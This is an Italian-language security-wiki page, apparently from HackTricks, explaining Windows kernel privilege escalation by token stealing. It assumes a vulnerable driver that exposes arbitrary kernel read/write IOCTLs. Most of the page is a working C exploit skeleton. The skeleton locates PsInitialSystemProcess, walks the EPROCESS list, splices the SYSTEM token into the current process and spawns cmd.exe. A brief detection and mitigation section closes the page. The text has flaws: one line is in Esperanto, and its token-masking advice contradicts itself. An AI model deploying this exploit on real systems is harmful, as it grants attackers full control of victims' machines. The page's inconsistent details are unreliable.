# <span class="translation-source-anchor" id="windows-kernel-eop-token-stealing-with-arbitrary-kernel-rw"></span>EoP del kernel di Windows: furto del token con lettura/scrittura arbitraria del kernel

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Panoramica

Se un driver vulnerabile espone un IOCTL che fornisce a un attaccante primitive di lettura e/o scrittura arbitrarie del kernel, spesso è possibile ottenere l'elevazione a NT AUTHORITY\SYSTEM rubando un token di accesso SYSTEM. La tecnica copia il puntatore Token dall'EPROCESS di un processo SYSTEM nell'EPROCESS del processo corrente.<sup>[[2]](#references)</sup>

Kial tio funkcias:
- Ogni processo ha una struttura EPROCESS che contiene, tra gli altri campi, un Token (in realtà un EX_FAST_REF a un oggetto token).
- Il processo SYSTEM (PID 4) dispone di un token con tutti i privilegi abilitati.
- Sostituendo EPROCESS.Token del processo corrente con il puntatore al token SYSTEM, il processo corrente viene eseguito immediatamente come SYSTEM.<sup>[[1]](#references)</sup>

> Gli offset in EPROCESS variano a seconda della versione di Windows. Determinali dinamicamente (tramite simboli) oppure usa costanti specifiche per versione. Ricorda inoltre che EPROCESS.Token è un EX_FAST_REF (i 3 bit meno significativi sono flag del conteggio dei riferimenti).

## <span class="translation-source-anchor" id="high-level-steps"></span>Passaggi generali

1) Individua la base di ntoskrnl.exe e risolvi l'indirizzo di PsInitialSystemProcess.
   - Dalla modalità utente, usa NtQuerySystemInformation(SystemModuleInformation) o EnumDeviceDrivers per ottenere le basi dei driver caricati.
   - Aggiungi l'offset di PsInitialSystemProcess (ricavato dai simboli o dal reverse engineering) alla base del kernel per ottenerne l'indirizzo.
2) Leggi il puntatore in PsInitialSystemProcess → è un puntatore del kernel all'EPROCESS di SYSTEM.
3) Dall'EPROCESS di SYSTEM, leggi gli offset di UniqueProcessId e ActiveProcessLinks per percorrere l'elenco doppiamente concatenato delle strutture EPROCESS (ActiveProcessLinks.Flink/Blink) finché non trovi l'EPROCESS il cui UniqueProcessId corrisponde a GetCurrentProcessId(). Conserva entrambi:
   - EPROCESS_SYSTEM (per SYSTEM)
   - EPROCESS_SELF (per il processo corrente)
4) Leggi il valore del token SYSTEM: Token_SYS = *(EPROCESS_SYSTEM + TokenOffset).
   - Azzera i 3 bit meno significativi: Token_SYS_masked = Token_SYS & ~0xF (comunemente ~0xF o ~0x7 a seconda della build; su x64 si usano i 3 bit meno significativi — maschera 0xFFFFFFFFFFFFFFF8).
5) Opzione A (comune): conserva i 3 bit meno significativi del token corrente e aggiungili al puntatore SYSTEM per mantenere coerente il conteggio dei riferimenti incorporato.
   - Il mio token = *(EPROCESS_SELF + TokenOffset)
   - Token_NEW = (Token_SYS_masked | (Token_ME & 0x7))
6) Scrivi Token_NEW in (EPROCESS_SELF + TokenOffset) usando la primitiva di scrittura del kernel.
7) Il processo corrente ora è SYSTEM. Facoltativamente, avvia un nuovo cmd.exe o powershell.exe per verificarlo.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="pseudocode"></span>Pseudocodice

Di seguito è riportato uno scheletro che usa solo due IOCTL di un driver vulnerabile: uno per la lettura di 8 byte dal kernel e uno per la scrittura di 8 byte nel kernel. Sostituiscili con l’interfaccia del tuo driver.<sup>[[1]](#references)</sup>

```c
#include <Windows.h>
#include <Psapi.h>
#include <stdint.h>

// Device + IOCTLs are driver-specific
#define DEV_PATH   "\\\\.\\VulnDrv"
#define IOCTL_KREAD  CTL_CODE(FILE_DEVICE_UNKNOWN, 0x801, METHOD_BUFFERED, FILE_ANY_ACCESS)
#define IOCTL_KWRITE CTL_CODE(FILE_DEVICE_UNKNOWN, 0x802, METHOD_BUFFERED, FILE_ANY_ACCESS)

// Version-specific (examples only – resolve per build!)
static const uint32_t Off_EPROCESS_UniquePid    = 0x448; // varies
static const uint32_t Off_EPROCESS_Token        = 0x4b8; // varies
static const uint32_t Off_EPROCESS_ActiveLinks  = 0x448 + 0x8; // often UniquePid+8, varies

BOOL kread_qword(HANDLE h, uint64_t kaddr, uint64_t *out) {
    struct { uint64_t addr; } in; struct { uint64_t val; } outb; DWORD ret;
    in.addr = kaddr; return DeviceIoControl(h, IOCTL_KREAD, &in, sizeof(in), &outb, sizeof(outb), &ret, NULL) && (*out = outb.val, TRUE);
}
BOOL kwrite_qword(HANDLE h, uint64_t kaddr, uint64_t val) {
    struct { uint64_t addr, val; } in; DWORD ret;
    in.addr = kaddr; in.val = val; return DeviceIoControl(h, IOCTL_KWRITE, &in, sizeof(in), NULL, 0, &ret, NULL);
}

// Get ntoskrnl base (one option)
uint64_t get_nt_base(void) {
    LPVOID drivers[1024]; DWORD cbNeeded;
    if (EnumDeviceDrivers(drivers, sizeof(drivers), &cbNeeded) && cbNeeded >= sizeof(LPVOID)) {
        return (uint64_t)drivers[0]; // first is typically ntoskrnl
    }
    return 0;
}

int main(void) {
    HANDLE h = CreateFileA(DEV_PATH, GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) return 1;

    // 1) Resolve PsInitialSystemProcess
    uint64_t nt = get_nt_base();
    uint64_t PsInitialSystemProcess = nt + /*offset of symbol*/ 0xDEADBEEF; // resolve per build

    // 2) Read SYSTEM EPROCESS
    uint64_t EPROC_SYS; kread_qword(h, PsInitialSystemProcess, &EPROC_SYS);

    // 3) Walk ActiveProcessLinks to find current EPROCESS
    DWORD myPid = GetCurrentProcessId();
    uint64_t cur = EPROC_SYS; // list is circular
    uint64_t EPROC_ME = 0;
    do {
        uint64_t pid; kread_qword(h, cur + Off_EPROCESS_UniquePid, &pid);
        if ((DWORD)pid == myPid) { EPROC_ME = cur; break; }
        uint64_t flink; kread_qword(h, cur + Off_EPROCESS_ActiveLinks, &flink);
        cur = flink - Off_EPROCESS_ActiveLinks; // CONTAINING_RECORD
    } while (cur != EPROC_SYS);

    // 4) Read tokens
    uint64_t tok_sys, tok_me;
    kread_qword(h, EPROC_SYS + Off_EPROCESS_Token, &tok_sys);
    kread_qword(h, EPROC_ME  + Off_EPROCESS_Token, &tok_me);

    // 5) Mask EX_FAST_REF low bits and splice refcount bits
    uint64_t tok_sys_mask = tok_sys & ~0xF; // or ~0x7 on some builds
    uint64_t tok_new = tok_sys_mask | (tok_me & 0x7);

    // 6) Write back
    kwrite_qword(h, EPROC_ME + Off_EPROCESS_Token, tok_new);

    // 7) We are SYSTEM now
    system("cmd.exe");
    return 0;
}
```

Notes:
- Offset: usa `dt nt!_EPROCESS` di WinDbg con i PDB del sistema di destinazione, oppure un caricatore di simboli in fase di esecuzione, per ottenere gli offset corretti. Non inserirli nel codice alla cieca.
- Maschera: su x64, il token è un EX_FAST_REF; i 3 bit meno significativi rappresentano il conteggio dei riferimenti. Mantenere i bit meno significativi originali del token evita incoerenze immediate nel conteggio dei riferimenti.
- Stabilità: è preferibile elevare il processo corrente; se elevi un processo ausiliario di breve durata, potresti perdere i privilegi SYSTEM quando termina.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="detection--mitigation"></span>Rilevamento e mitigazione
- La causa principale è il caricamento di driver di terze parti non firmati o non attendibili che espongono IOCTL con privilegi elevati.
- L’elenco di blocco dei driver del kernel (HVCI/CI), DeviceGuard e le regole di riduzione della superficie di attacco possono impedire il caricamento di driver vulnerabili.
- Gli strumenti EDR possono monitorare sequenze IOCTL sospette che consentono letture/scritture arbitrarie e la sostituzione dei token.

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [HTB Reaper: fuga di informazioni tramite format string + BOF sullo stack → ROP con VirtualAlloc (RCE) e furto del token del kernel](https://0xdf.gitlab.io/2025/08/26/htb-reaper.html)
- [2] [FuzzySecurity – Windows Kernel ExploitDev (esempi di furto dei token)](https://www.fuzzysecurity.com/tutorials/expDev/17.html)

{{#include ../../banners/hacktricks-training.md}}
